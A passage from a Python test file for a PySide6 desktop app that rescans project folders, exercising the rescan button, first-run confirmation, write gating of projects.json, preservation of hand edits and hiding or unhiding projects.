    qtbot.waitUntil(lambda: not window._rescan_in_flight, timeout=5000)


def test_a_window_with_nothing_to_rescan_has_no_rescan_button(qtbot, built) -> None:
    """No context, no button. An enabled control that cannot work is worse than
    an absent one, and every pre-LWSM-1131 window is built this way."""
    window, _ = window_for(qtbot, built, [record("a", 3000)], FakeProbe())
    assert window._rescan_button is None
    window.shutdown()


def test_the_rescan_button_is_retranslated_with_its_menu_entry(
    qtbot, built, tmp_path
) -> None:
    """`_set_registry_writers_enabled` calls the button and the menu entry "one control
    with two faces", and `changeEvent` claims the shape of a generated
    `retranslateUi`. Both were false for the button: its label was set once at
    construction and `setText` was never called on it again, so a language
    change left the window's most prominent control in the old language
    (LWSM-1177). A `QPushButton` takes its accessible name from its text
    (`§ O8`), so a screen reader was given the stale string too — asserted
    here through the text, which is the single source both read.

    The menu entry is asserted as well, so the test cannot pass by both faces
    going stale together.
    """
    from PySide6.QtCore import QCoreApplication, QEvent, QTranslator
    from PySide6.QtWidgets import QApplication

    class Shouting(QTranslator):
        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            return sourceText.upper()

    window, _ = rescan_window(
        qtbot, built, [record("a", 5005)], tmp_path, FakeScanResult()
    )
    button = window._rescan_button
    assert button.text() == "Rescan", "precondition: built untranslated"

    translator = Shouting()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        # Delivered by hand for the reason
        # `test_a_translator_installed_later_reaches_an_existing_row` records.
        QApplication.sendEvent(window, QEvent(QEvent.Type.LanguageChange))

        assert window._rescan_action.text() == "&RESCAN PROJECTS"
        assert button.text() == "RESCAN"
    finally:
        app.removeTranslator(translator)
    window.shutdown()


def test_a_rescan_adds_a_new_project_and_says_so(qtbot, built, tmp_path) -> None:
    project = tmp_path / "roots" / "web"
    scan = FakeScanResult(
        projects=(FakeDetected(project, "web", port=FakePortFinding(3000)),)
    )
    saves: list = []
    window, controller = rescan_window(qtbot, built, [], tmp_path, scan, saves=saves)

    run_rescan(qtbot, window)

    assert [row.name for row in controller.rows()] == ["web"]
    # A first run says what it saved out of what it found (LWSM-1008); a later
    # rescan's "Rescan: 1 new" is `summarise_merge`'s, tested directly below.
    assert "Listed 1 of 1 projects" in message_of(window)
    assert saves, "first run must write, or projects.json never comes into existence"
    window.shutdown()


def two_project_scan(tmp_path: Path) -> FakeScanResult:
    roots = tmp_path / "roots"
    return FakeScanResult(
        projects=(
            FakeDetected(roots / "api", "api", port=FakePortFinding(8000)),
            FakeDetected(roots / "web", "web", port=FakePortFinding(3000)),
        ),
        skipped=("'notes': no launcher matched",),
    )


def test_a_first_run_hides_the_unticked_projects_for_good(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1008, LWSM-1673: an unticked project is saved as hidden, so the next
    Rescan knows it and does not list it as new."""
    asked: list = []

    def untick_api(records, skipped):
        asked.append(([record.name for record in records], skipped))
        return [
            dataclasses.replace(record, hidden=record.name == "api")
            for record in records
        ]

    saves: list = []
    window, controller = rescan_window(
        qtbot,
        built,
        [],
        tmp_path,
        two_project_scan(tmp_path),
        saves=saves,
        confirm_first_run=untick_api,
    )

    run_rescan(qtbot, window)

    assert asked == [(["api", "web"], ("'notes': no launcher matched",))]
    saved = {record.name: record.hidden for record in saves[0][1]}
    assert saved == {"api": True, "web": False}
    api = window._rows[tmp_path / "roots" / "api"]
    assert api.isHidden()
    assert "Listed 1 of 2 projects" in message_of(window)
    assert not window.is_first_run(), "a saved first run must not ask again"

    run_rescan(qtbot, window)

    assert message_of(window) == "Rescan: no changes"
    assert {record.name: record.hidden for record in controller.records()} == saved

    window._show_hidden_action.setChecked(True)
    assert not api.isHidden()
    window.shutdown()


def test_not_now_on_a_first_run_saves_nothing_and_asks_again(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1008: Not now writes no file, lists nothing, and stays a first run."""
    saves: list = []
    window, controller = rescan_window(
        qtbot,
        built,
        [],
        tmp_path,
        two_project_scan(tmp_path),
        saves=saves,
        confirm_first_run=lambda _records, _skipped: None,
    )

    run_rescan(qtbot, window)

    assert saves == []
    assert controller.rows() == []
    assert "Nothing saved" in message_of(window)
    assert window.is_first_run()
    window.shutdown()


def _first_run_scan(tmp_path: Path, units_unavailable: bool) -> FakeScanResult:
    return dataclasses.replace(
        two_project_scan(tmp_path), units_unavailable=units_unavailable
    )


@pytest.mark.parametrize("unavailable", [True, False])
def test_the_first_run_dialog_is_told_whether_services_could_be_checked(
    qtbot, built, tmp_path, monkeypatch, unavailable
) -> None:
    """User, 2026-11-14: with systemd unreachable the scan's unit lookup did
    not run, so the list starts unticked rather than on a wrong guess."""
    from lwsm import firstrun

    told: list = []

    def ask(records, skipped, parent, units_unavailable=False):
        told.append(units_unavailable)
        return list(records)

    monkeypatch.setattr(firstrun, "ask_first_run", ask)
    window, _ = rescan_window(
        qtbot,
        built,
        [],
        tmp_path,
        _first_run_scan(tmp_path, unavailable),
        confirm_first_run=None,
    )

    run_rescan(qtbot, window)

    assert told == [unavailable]
    window.shutdown()


def test_a_first_run_with_no_services_checked_lists_only_what_is_ticked(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """Through the real dialog: nothing ticked, so Save hides them all; ticking
    one by hand lists that one."""
    from PySide6.QtWidgets import QDialog

    from lwsm.firstrun import FirstRunDialog

    shown: list = []

    def tick_web_then_accept(self) -> QDialog.DialogCode:
        shown.append([box.isChecked() for box in self._boxes])
        self._boxes[1].setChecked(True)
        return QDialog.DialogCode.Accepted

    monkeypatch.setattr(FirstRunDialog, "exec", tick_web_then_accept)
    saves: list = []
    window, controller = rescan_window(
        qtbot,
        built,
        [],
        tmp_path,
        _first_run_scan(tmp_path, True),
        saves=saves,
        confirm_first_run=None,
    )

    run_rescan(qtbot, window)

    assert shown == [[False, False]]
    assert [r.name for r in controller.records() if not r.hidden] == ["web"]
    assert "Listed 1 of 2 projects" in message_of(window)
    window.shutdown()


def test_a_rescan_with_a_saved_list_does_not_ask(qtbot, built, tmp_path) -> None:
    """The confirmation is for the first run only; later rescans merge as before."""
    asked: list = []
    window, _ = rescan_window(
        qtbot,
        built,
        [],
        tmp_path,
        two_project_scan(tmp_path),
        load=LoadResult(records=[], reasons=[], rows_refused=0),
        confirm_first_run=lambda records, skipped: asked.append(records),
    )

    run_rescan(qtbot, window)

    assert asked == []
    assert "Rescan: 2 new" in message_of(window)
    window.shutdown()


def test_a_rescan_asks_again_whose_unit_holds_a_port(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1501 (LWSM-1462 d). ADR-0003's answer for a unit holding a port is
    kept, so a poll does not ask `systemctl` every second. It was kept for the
    whole session, so a unit file edited later was never checked again. Rescan
    is where the user asks the app to look again, and it drops the answers."""
    project = tmp_path / "roots" / "web"
    monkeypatch.setattr(
        controller_module, "unit_for_pid", lambda pid: "app-x@autostart.service"
    )
    asked: list[Path] = []

    def belongs(unit: str, path: Path) -> bool:
        asked.append(path)
        return True

    monkeypatch.setattr(controller_module, "unit_belongs_to", belongs)
    window, controller = rescan_window(
        qtbot,
        built,
        [ProjectRecord(path=project, name="web", port=3000, port_override=None)],
        tmp_path,
        FakeScanResult(
            projects=(FakeDetected(project, "web", port=FakePortFinding(3000)),)
        ),
        load=LoadResult(records=[], reasons=[], rows_refused=0),
    )
    held = PortSnapshot(frozenset({3000}), {3000: 9999})
    controller._on_snapshot(held)
    controller._on_snapshot(held)
    assert asked == [project], "precondition: the answer is kept between polls"

    run_rescan(qtbot, window)
    controller._on_snapshot(held)

    assert asked == [project, project]
    window.shutdown()


def test_what_a_rescan_skipped_reaches_the_app_log(
    qtbot, built, tmp_path, caplog
) -> None:
    """review-code 2026-10-01 L4-H1: `ScanResult.skipped` had no reader, so a
    refused launcher, a masked unit or a missing `systemctl` vanished — while
    the scanner bounds and quotes those reasons for a surface meant to show
    them, and the spec calls one "the branch an operator will want to see"."""
    scan = FakeScanResult(skipped=("'web': launcher 'start.sh' is group-writable",))
    window, _controller = rescan_window(qtbot, built, [], tmp_path, scan)

    with caplog.at_level(logging.INFO, logger="lwsm.mergetask"):
        run_rescan(qtbot, window)

    assert any(
        "group-writable" in message and "skipped" in message
        for message in caplog.messages
    ), caplog.messages
    window.shutdown()


def test_a_first_run_finding_nothing_still_creates_the_file(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1131 § 4.4: with no file yet, a rescan writes even when it finds
    nothing — both sets are empty, so the difference trigger alone says no,
    and projects.json would never come into existence."""
    saves: list = []
    window, _ = rescan_window(
        qtbot, built, [], tmp_path, FakeScanResult(projects=()), saves=saves
    )

    run_rescan(qtbot, window)

    assert saves, "a first run that found nothing did not create the file"
    assert saves[0][1] == []
    window.shutdown()


def test_a_rescan_that_changes_nothing_says_so_and_does_not_write(
    qtbot, built, tmp_path
) -> None:
    """§ 4.4's single write trigger: record CONTENT differing from the load.

    A no-op rewrite churns the file's mtime and widens the only window in which
    a concurrent writer can lose an edit, for no gain.
    """
    project = tmp_path / "roots" / "web"
    stored = ProjectRecord(
        path=project,
        name="web",
        port=3000,
        kind=LauncherKind.SHELL,
        argv=("./start.sh",),
        added="2026-08-01T00:00:00Z",
        # The provenance the scan reports, stored already: without it the
        # rescan has something to save (LWSM-1385 § 4.4).
        port_from=registry.PortFinding(3000, registry.PortRule.EXPLICIT, "start.sh"),
    )
    scan = FakeScanResult(
        projects=(FakeDetected(project, "web", port=FakePortFinding(3000)),)
    )
    saves: list = []
    window, _ = rescan_window(
        qtbot,
        built,
        [stored],
        tmp_path,
        scan,
        load=LoadResult(records=[stored], reasons=[], rows_refused=0),
        saves=saves,
    )

    run_rescan(qtbot, window)

    assert message_of(window) == "Rescan: no changes"
    assert saves == [], "an all-unchanged merge must not rewrite the file"
    window.shutdown()


def test_a_flag_only_outcome_does_not_write(qtbot, built, tmp_path) -> None:
    """*missing* changes the report and not one field, so it must not write."""
    stored = ProjectRecord(path=tmp_path / "roots" / "gone", name="gone")
    saves: list = []
    window, _ = rescan_window(
        qtbot,
        built,
        [stored],
        tmp_path,
        FakeScanResult(),
        load=LoadResult(records=[stored], reasons=[], rows_refused=0),
        saves=saves,
    )

    run_rescan(qtbot, window)

    assert "1 missing" in message_of(window)
    assert saves == []
    window.shutdown()


@pytest.mark.parametrize("outcome", ["not re-observed", "duplicate identity"])
def test_the_other_flag_only_outcomes_do_not_write(
    qtbot, built, tmp_path, outcome: str
) -> None:
    """LWSM-1131 § 4.4 names three flag-only outcomes; the test above covers
    *missing* (LWSM-1398). Each leaves every field identical, so none writes."""
    roots = tmp_path / "roots"
    web = roots / "web"
    web.mkdir(parents=True)
    scanned = FakeScanResult(projects=(FakeDetected(web, "web"),))
    if outcome == "not re-observed":
        # Found again, but its port could not be read: kept, and flagged.
        stored = [
            ProjectRecord(
                path=web,
                name="web",
                port=3000,
                kind=LauncherKind.SHELL,
                argv=("./start.sh",),
            )
        ]
        summary = "1 port no longer detected"
    else:
        link = tmp_path / "linked"
        link.symlink_to(roots)
        stored = [
            ProjectRecord(
                path=web, name="web", kind=LauncherKind.SHELL, argv=("./start.sh",)
            ),
            ProjectRecord(
                path=link / "web",
                name="web again",
                kind=LauncherKind.SHELL,
                argv=("./start.sh",),
            ),
        ]
        summary = "1 duplicate"
    saves: list = []
    window, _ = rescan_window(
        qtbot,
        built,
        stored,
        tmp_path,
        scanned,
        load=LoadResult(records=stored, reasons=[], rows_refused=0),
        saves=saves,
    )

    run_rescan(qtbot, window)

    assert summary in message_of(window), message_of(window)
    assert saves == []
    window.shutdown()


def test_a_rescan_write_passes_the_startup_load_to_the_writer(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1131 § 4.4: the slot owns the gate by handing `save_projects` the
    load it started with, as `load=` (LWSM-1398). The writer refuses on what
    that load says, so a slot passing anything else turns the gate off."""
    web = tmp_path / "roots" / "web"
    web.mkdir(parents=True)
    stored = [ProjectRecord(path=web, name="web", argv=("./old.sh",))]
    load = LoadResult(records=stored, reasons=[], rows_refused=0)
    saves: list = []
    window, _ = rescan_window(
        qtbot,
        built,
        stored,
        tmp_path,
        FakeScanResult(projects=(FakeDetected(web, "web"),)),
        load=load,
        saves=saves,
    )

    run_rescan(qtbot, window)

    assert len(saves) == 1, "the changed launcher must be written"
    assert saves[0][2] is load
    window.shutdown()


def test_a_successful_write_stops_the_next_identical_rescan(
    qtbot, built, tmp_path
) -> None:
    """The refresh after a successful save, which nothing measured.

    A first run has no file, so the gate writes unconditionally — and stays
    that way for the session unless the save teaches it what is now on disk.
    Without the refresh every later rescan rewrites an unchanged file, churning
    its mtime and widening the only window in which a concurrent writer can
    lose an edit. Found by mutating the refresh out while shipping LWSM-1185;
    every test stayed green.
    """
    project = tmp_path / "roots" / "web"
    scan = FakeScanResult(projects=(FakeDetected(project, "web"),))
    saves: list = []
    window, _ = rescan_window(qtbot, built, [], tmp_path, scan, saves=saves)

    run_rescan(qtbot, window)
    assert len(saves) == 1, "first run must create the file"

    run_rescan(qtbot, window)
    assert len(saves) == 1, (
        "nothing changed, and the save told the gate what is on disk"
    )
    window.shutdown()


def test_a_read_only_session_reports_rather_than_writing(
    qtbot, built, tmp_path
) -> None:
    """The gate is LWSM-1007's and the SLOT owns it — nothing re-implements it.

    A load that refused a row still merges and still reports; the writer
    refuses, and the user is told the rescan was not saved.
    """
    project = tmp_path / "roots" / "web"

    def refusing_save(path, merged, *, load) -> None:
        raise RegistryError("2 row(s) were refused at load")

    controller = build_controller(built, [], FakeProbe())
    files = registry.ProjectsFile(
        tmp_path / "projects.json",
        save=refusing_save,
    )
    context = mergetask.RescanContext(
        roots=(tmp_path / "roots",),
        scan=lambda _roots: FakeScanResult(projects=(FakeDetected(project, "web"),)),
        now=lambda: "2026-08-14T09:00:00Z",
    )
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        rescan=context,
        projects_file=files,
        load=LoadResult(records=[], reasons=["bad row"], rows_refused=2),
    )
    qtbot.addWidget(window)

    run_rescan(qtbot, window)

    message = message_of(window)
    assert "not saved" in message
    assert "refused at load" in message
    assert [row.name for row in controller.rows()] == ["web"], (
        "the merge still runs and is still shown; only the write is refused"
    )
    window.shutdown()


def test_a_refused_write_is_retried_by_the_next_rescan(qtbot, built, tmp_path) -> None:
    """LWSM-1166: the gate compares against the LOAD, never the in-memory set.

    `_apply_merge` calls `set_records` unconditionally, so after a refused write
    the in-memory set already holds the merge. A gate reading that set finds no
    difference on the next rescan, writes nothing, and reports "no changes" —
    the app looks healthy while nothing has ever been persisted. Any transient
    failure (read-only mount, ENOSPC) has the same shape, so the retry the user
    makes is silently a no-op.

    The two rescans are asserted against each other in one test: a gate that
    never writes passes the second half alone, and a gate that always writes
    passes the first half alone.
    """
    project = tmp_path / "roots" / "web"
    attempts: list = []

    def refusing_save(path, merged, *, load) -> None:
        attempts.append(list(merged))
        raise RegistryError("read-only file system")

    controller = build_controller(built, [], FakeProbe())
    files = registry.ProjectsFile(
        tmp_path / "projects.json",
        save=refusing_save,
    )
    context = mergetask.RescanContext(
        roots=(tmp_path / "roots",),
        scan=lambda _roots: FakeScanResult(projects=(FakeDetected(project, "web"),)),
        now=lambda: "2026-08-14T09:00:00Z",
    )
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        rescan=context,
        projects_file=files,
        load=LoadResult(records=[], reasons=[], rows_refused=0),
    )
    qtbot.addWidget(window)

    run_rescan(qtbot, window)
    assert len(attempts) == 1
    assert "not saved" in message_of(window)

    run_rescan(qtbot, window)
    assert len(attempts) == 2, (
        "the second rescan must try again: nothing has reached the disk yet"
    )
    assert "not saved" in message_of(window), (
        "and must still say so, rather than reporting no changes"
    )
    window.shutdown()


def test_a_top_level_key_survives_the_second_save_of_a_session(
    qtbot, built, tmp_path
) -> None:
    """review-code 2026-11-04 L02-H1: the load rebuilt after a save left out
    `unknown`, so the FIRST save kept a key a newer build wrote at the top of
    the file and the SECOND erased it with nothing said. LWSM-1038's automatic
    confirmed-port save makes a second save the ordinary case.

    Two real saves through the real writer, because the defect is in what one
    save hands the next: a fake writer that records its arguments would also
    see it, but only a file read back shows that the key is gone.
    """
    path = tmp_path / "projects.json"
    registry.save_projects(
        path,
        [record("a", 3000)],
        load=LoadResult([], [], 0, unknown=(("later_key", '{"kept":[1,2]}'),)),
    )
    loaded = registry.load_projects(path)
    assert loaded.unknown, "precondition: the load kept the key"
    controller = build_controller(built, list(loaded.records), FakeProbe())
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        projects_file=registry.ProjectsFile(path),
        load=loaded,
    )
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    project = controller.records()[0].path

    window.set_project_hidden(project, True)
    assert json.loads(path.read_text(encoding="utf-8"))["later_key"] == {
        "kept": [1, 2]
    }, "precondition: the first save kept it"
    window.set_project_hidden(project, False)

    document = json.loads(path.read_text(encoding="utf-8"))
    assert document["projects"][0].get("hidden", False) is False, (
        "precondition: the second save reached the disk"
    )
    assert document.get("later_key") == {"kept": [1, 2]}, (
        "the second save erased a key this build does not know"
    )
    window.shutdown()


def _window_over_a_real_file(qtbot, built, tmp_path):
    """A window loaded from a real `projects.json`, saving through the real
    writer, for the LWSM-1434 tests: the defect is what reaches the disk."""
    path = tmp_path / "projects.json"
    registry.save_projects(path, [record("a", 3000)], load=RegistryMissing("first"))
    loaded = registry.load_projects(path)
    controller = build_controller(built, list(loaded.records), FakeProbe())
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        projects_file=registry.ProjectsFile(path),
        load=loaded,
    )
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    return window, controller, path


_HAND_EDITED = b'{"schema_version": 1, "projects": [{"path": "/srv/b", "name": "b"}]}\n'


def test_a_save_over_a_hand_edit_says_where_the_edit_was_kept(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1434: the file was edited by hand while the app ran. The save
    keeps that version beside it and the banner names the file."""
    window, controller, path = _window_over_a_real_file(qtbot, built, tmp_path)
    path.write_bytes(_HAND_EDITED)

    window.set_project_hidden(controller.records()[0].path, True)

    kept = sorted(tmp_path.glob("projects.json.edited-*"))
    assert len(kept) == 1 and kept[0].read_bytes() == _HAND_EDITED
    shown = message_of(window)
    assert "is hidden" in shown, "the save's own message must stay"
    assert "changed outside the app" in shown and kept[0].name in shown
    window.shutdown()


def test_an_automatic_save_over_a_hand_edit_is_announced(
    qtbot, built, tmp_path
) -> None:
    """The confirmed-port save is silent by design (LWSM-1038), but one that
    moved a hand edit aside must say so: the user did nothing to cause it."""
    window, controller, path = _window_over_a_real_file(qtbot, built, tmp_path)
    window.set_project_hidden(controller.records()[0].path, True)
    window.set_status_message("")
    path.write_bytes(_HAND_EDITED)
    edited = [dataclasses.replace(controller.records()[0], confirmed_port=3000)]
    controller.set_records(edited)

    controller.confirmed_ports_changed.emit()

    kept = sorted(tmp_path.glob("projects.json.edited-*"))
    assert len(kept) == 1 and kept[0].read_bytes() == _HAND_EDITED
    assert "changed outside the app" in message_of(window)
    window.shutdown()


def test_an_automatic_save_that_is_not_durable_still_announces_the_set_aside(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1495 (3): when the same save also could not be made durable, the
    exception replaced the returned path and the banner showed nothing."""
    from lwsm.configfile import ConfigFileNotDurable

    window, controller, path = _window_over_a_real_file(qtbot, built, tmp_path)
    window.set_status_message("")
    path.write_bytes(_HAND_EDITED)
    real = registry.write_atomically

    def not_durable(target, data, **kwargs):
        real(target, data, **kwargs)
        raise ConfigFileNotDurable(f"{target}: written, but not made durable")

    monkeypatch.setattr(registry, "write_atomically", not_durable)
    controller.set_records(
        [dataclasses.replace(controller.records()[0], confirmed_port=3000)]
    )

    controller.confirmed_ports_changed.emit()

    kept = sorted(tmp_path.glob("projects.json.edited-*"))
    assert len(kept) == 1 and kept[0].read_bytes() == _HAND_EDITED
    shown = message_of(window)
    assert "changed outside the app" in shown and kept[0].name in shown
    window.shutdown()


def test_a_silent_save_with_nothing_set_aside_shows_nothing(
    qtbot, built, tmp_path
) -> None:
    """Guard: the announcement must not turn every confirmed-port save, or
    a failed one, into a banner (LWSM-1038 § 4.3 keeps them silent)."""
    window, controller, _path = _window_over_a_real_file(qtbot, built, tmp_path)
    controller.set_records(
        [dataclasses.replace(controller.records()[0], confirmed_port=3000)]
    )

    controller.confirmed_ports_changed.emit()

    assert message_of(window) == ""
    window.shutdown()


def test_a_rescan_that_raises_re_enables_the_button(qtbot, built, tmp_path) -> None:
    """PySide6 swallows an exception escaping `QRunnable.run()` and emits no
    signal, so without the catch-all the in-flight flag stays set and Rescan
    never comes back."""
    controller = build_controller(built, [], FakeProbe())

    def exploding_scan(_roots):
        raise RuntimeError("the scanner fell over")

    files = registry.ProjectsFile(
        tmp_path / "projects.json",
        save=lambda *a, **k: None,
    )
    context = mergetask.RescanContext(
        roots=(tmp_path / "roots",),
        scan=exploding_scan,
        now=lambda: "2026-08-14T09:00:00Z",
    )
    window = MainWindow(
        controller, Theme.default(), [], rescan=context, projects_file=files
    )
    qtbot.addWidget(window)

    run_rescan(qtbot, window)

    assert window._rescan_button.isEnabled()
    assert "Rescan failed" in message_of(window)
    window.shutdown()


def test_a_writer_that_escapes_the_slot_still_re_enables_the_button(
    qtbot, built, tmp_path
) -> None:
    """`_finish_rescan` is the only place `setEnabled(True)` happens, and it sat
    after the try block rather than in a `finally` (LWSM-1135).

    So anything the slot does not catch disabled Rescan for the rest of the
    session — which is exactly what a raw `OSError` out of `save_projects` did,
    with PySide6 swallowing the traceback so nothing said why. The guard is on
    the mechanism, not on that one exception: this raises something
    `_on_rescan_done` has never claimed to handle.
    """
    controller = build_controller(built, [], FakeProbe())

    def escaping_save(path, merged, *, load) -> None:
        raise OSError("the disk went away")

    files = registry.ProjectsFile(
        tmp_path / "projects.json",
        save=escaping_save,
    )
    context = mergetask.RescanContext(
        roots=(tmp_path / "roots",),
        scan=lambda _roots: FakeScanResult(
            projects=(FakeDetected(tmp_path / "roots" / "web", "web"),)
        ),
        now=lambda: "2026-08-14T09:00:00Z",
    )
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        rescan=context,
        projects_file=files,
        load=RegistryMissing("first run"),
        confirm_first_run=accept_all,
    )
    qtbot.addWidget(window)

    run_rescan(qtbot, window)

    assert window._rescan_button.isEnabled(), (
        "Rescan must come back however the slot ended"
    )
    assert not window._rescan_in_flight
    assert "Rescan failed" in message_of(window), (
        "Qt swallows what escapes this slot, so it is reported here or nowhere"
    )
    assert "the disk went away" in message_of(window)
    window.shutdown()


def test_the_rescan_summary_names_each_outcome_count() -> None:
    """LWSM-1131 § 4.4: one count per rendered outcome, all six of them. The
    test below covers three, so a label lost from the other three went
    unseen (LWSM-1307)."""
    from lwsm import registry as reg

    counts = {
        reg.NEW: 1,
        reg.CHANGED: 2,
        reg.NOT_REOBSERVED: 3,
        reg.OVERRIDE_DIFFERS: 4,
        reg.DUPLICATE_IDENTITY: 5,
        reg.MISSING: 6,
    }

    assert mainwindow.summarise_merge(counts) == (
        "Rescan: 1 new, 2 changed, 3 port no longer detected, "
        "4 override differs, 5 duplicate, 6 missing"
    )


def test_the_summary_omits_zero_counts_and_never_renders_unchanged() -> None:
    """`unchanged` is counted because `counts` is the merge's own tally, and is
    the one outcome that is not news."""
    from lwsm import registry as reg

    assert mainwindow.summarise_merge(dict.fromkeys(reg.OUTCOMES, 0)) == (
        "Rescan: no changes"
    )
    assert mainwindow.summarise_merge({reg.UNCHANGED: 7}) == "Rescan: no changes"
    assert mainwindow.summarise_merge({reg.NEW: 2, reg.CHANGED: 1, reg.MISSING: 1}) == (
        "Rescan: 2 new, 1 changed, 1 missing"
    )


def test_the_summary_order_is_fixed_and_not_dict_order() -> None:
    """§ 4.4 pins the order, so a counts dict built in any order renders the
    same line — which a `for outcome, count in counts.items()` loop would not."""
    from lwsm import registry as reg

    backwards = {reg.MISSING: 1, reg.CHANGED: 1, reg.NEW: 1}
    assert (
        mainwindow.summarise_merge(backwards) == "Rescan: 1 new, 1 changed, 1 missing"
    )


# --- LWSM-1185: hiding a project ---------------------------------------------


def hide_window(qtbot, built, tmp_path, records, saves):
    """A window with a writer, so the hide toggle has somewhere to persist to."""
    return rescan_window(
        qtbot, built, records, tmp_path, FakeScanResult(projects=()), saves=saves
    )


def test_a_hidden_project_is_not_listed(qtbot, built, tmp_path) -> None:
    """`ProjectRecord.hidden` has been parsed, validated and persisted since
    LWSM-1007 and read by nothing. A stored flag no consumer honours looks
    exactly like a working feature from the file's side."""
    saves: list = []
    window, _ = hide_window(
        qtbot,
        built,
        tmp_path,
        [record("keep", 3000), dataclasses.replace(record("gone", 3001), hidden=True)],
        saves,
    )

    shown = [row._name.text() for row in window._visible_rows()]
    assert "keep" in " ".join(shown)
    assert "gone" not in " ".join(shown)
    window.shutdown()


def test_the_view_menu_shows_hidden_projects_again(qtbot, built, tmp_path) -> None:
    """Nothing may become unrecoverable without hand-editing the file (user
    decision, 2026-08-24). The toggle is what makes hiding reversible, and the
    marker is what says WHICH rows are back — as text, because colour alone
    carries no meaning to a screen reader."""
    saves: list = []
    window, _ = hide_window(
        qtbot,
        built,
        tmp_path,
        [dataclasses.replace(record("gone", 3001), hidden=True)],
        saves,
    )
    assert window._visible_rows() == []

    window._show_hidden_action.trigger()

    shown = window._visible_rows()
    assert len(shown) == 1
    assert "hidden" in shown[0]._name.text().casefold(), (
        "a row that is back must say why it is back"
    )
    assert "hidden" in shown[0].accessibleName().casefold(), (
        "and must say it to a screen reader, from the same rendered string"
    )

    window._show_hidden_action.trigger()
    assert window._visible_rows() == []
    window.shutdown()


def test_hiding_a_project_from_its_menu_persists_it(qtbot, built, tmp_path) -> None:
    """Driven through the ACTION, never the method it calls.

    A method whose whole value is being wired to something looks identical to a
    working one when its own unit test invokes it directly — the trap
    `CLAUDE.md` records against `rotate_if_needed`.
    """
    saves: list = []
    window, controller = hide_window(
        qtbot, built, tmp_path, [record("gone", 3001)], saves
    )
    row = row_named(window, "gone")

    # Through the CONTEXT MENU Qt will actually render, which under
    # `ActionsContextMenu` is exactly the widget's own action list. Reaching
    # for `row.hide_action` instead would test the method and not the wiring.
    assert row.contextMenuPolicy() == Qt.ContextMenuPolicy.ActionsContextMenu
    # The menu has a second entry since LWSM-1319; this test is about Hide.
    action = next(a for a in row.actions() if "hide" in a.text().casefold())
    action.trigger()

    assert [r.hidden for r in controller.records()] == [True]
    assert saves, "the choice must outlive the session"
    assert [r.hidden for r in saves[-1][1]] == [True]
    assert window._visible_rows() == [], "and the row goes away at once"
    window.shutdown()


def test_unhiding_a_project_puts_it_back(qtbot, built, tmp_path) -> None:
    saves: list = []
    window, controller = hide_window(
        qtbot,
        built,
        tmp_path,
        [dataclasses.replace(record("gone", 3001), hidden=True)],
        saves,
    )
    window._show_hidden_action.trigger()
    row = row_named(window, "gone")

    hide_or_show = [
        a
        for a in row.actions()
        if any(w in a.text().casefold() for w in ("hide", "show"))
    ]
    (action,) = hide_or_show
    assert "show" in action.text().casefold(), (
        "an already-hidden row must offer the way back, not the way in"
    )
    action.trigger()

    assert [r.hidden for r in controller.records()] == [False]
    assert [r.hidden for r in saves[-1][1]] == [False]
    window.shutdown()


def test_a_hide_made_while_a_rescan_is_in_flight_is_not_discarded(
    qtbot, built, tmp_path
) -> None:
    """The merge's stored half is snapshotted when the rescan STARTS.

    `set_project_hidden` writes from the controller's records, which are fresh;
    the rescan then landed carrying a stale copy of the same rows, the write
    gate saw a difference and saved it, and the hide was gone. The app had
    already said "gone is hidden" in the banner.

    The rescan is HELD OPEN inside that window rather than raced for: the scan
    blocks on an event until the hide has been applied, which is `CLAUDE.md`'s
    rule for a check-then-act — two calls issued back to back serialise on the
    GIL often enough that the broken code passes.
    """
    import threading

    release = threading.Event()
    entered = threading.Event()
    # The SAME project the window already holds, so the merge updates that
    # row rather than adding a second one: what is under test is the stale
    # user half landing on top, not discovery.
    project = Path("/srv/gone")

    def blocking_scan(_roots):
        entered.set()
        release.wait(timeout=5)
        return FakeScanResult(projects=(FakeDetected(project, "gone"),))

    saves: list = []

    def fake_save(path, merged, *, load) -> None:
        saves.append((path, list(merged), load))

    records = [record("gone", 3001)]
    controller = build_controller(built, list(records), FakeProbe())
    files = registry.ProjectsFile(
        tmp_path / "projects.json",
        save=fake_save,
    )
    context = mergetask.RescanContext(
        roots=(tmp_path / "roots",),
        scan=blocking_scan,
        now=lambda: "2026-08-14T09:00:00Z",
    )
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        rescan=context,
        projects_file=files,
        load=LoadResult(records=list(records), reasons=[], rows_refused=0),
    )
    qtbot.addWidget(window)

    window._start_rescan()
    assert entered.wait(timeout=5), "the scan never started"
    window.set_project_hidden(Path("/srv/gone"), True)
    release.set()
    qtbot.waitUntil(lambda: not window._rescan_in_flight, timeout=5000)

    assert [r.hidden for r in controller.records()] == [True], (
        "the rescan landed on top of a hide the user had already been told was saved"
    )
    assert [r.hidden for r in saves[-1][1]] == [True], (
        "and the last thing written to disk un-hid it"
    )
    window.shutdown()


def test_hidden_survives_a_rescan(qtbot, built, tmp_path) -> None:
    """`hidden` is a USER field, so a rescan refreshes the detected half around
    it. Asserted rather than assumed — LWSM-1007 INV-1 is what keeps the two
    halves complete, and a field dropped from `USER_FIELDS` would be silent."""
    assert "hidden" in registry.USER_FIELDS


# --- LWSM-1016: open in browser ----------------------------------------------


def opening_window(
    qtbot, built, records, probe, opened: list, managed=None, disclose=None, pids=None
) -> MainWindow:
    """A window whose `openUrl` is a spy — a test must never launch a browser.

    Every record counts as managed unless the caller says otherwise: these tests
    are about the URL and the click, and a window supervising nothing would
    disable Open on every row and make all of them pass for the wrong reason.
    """
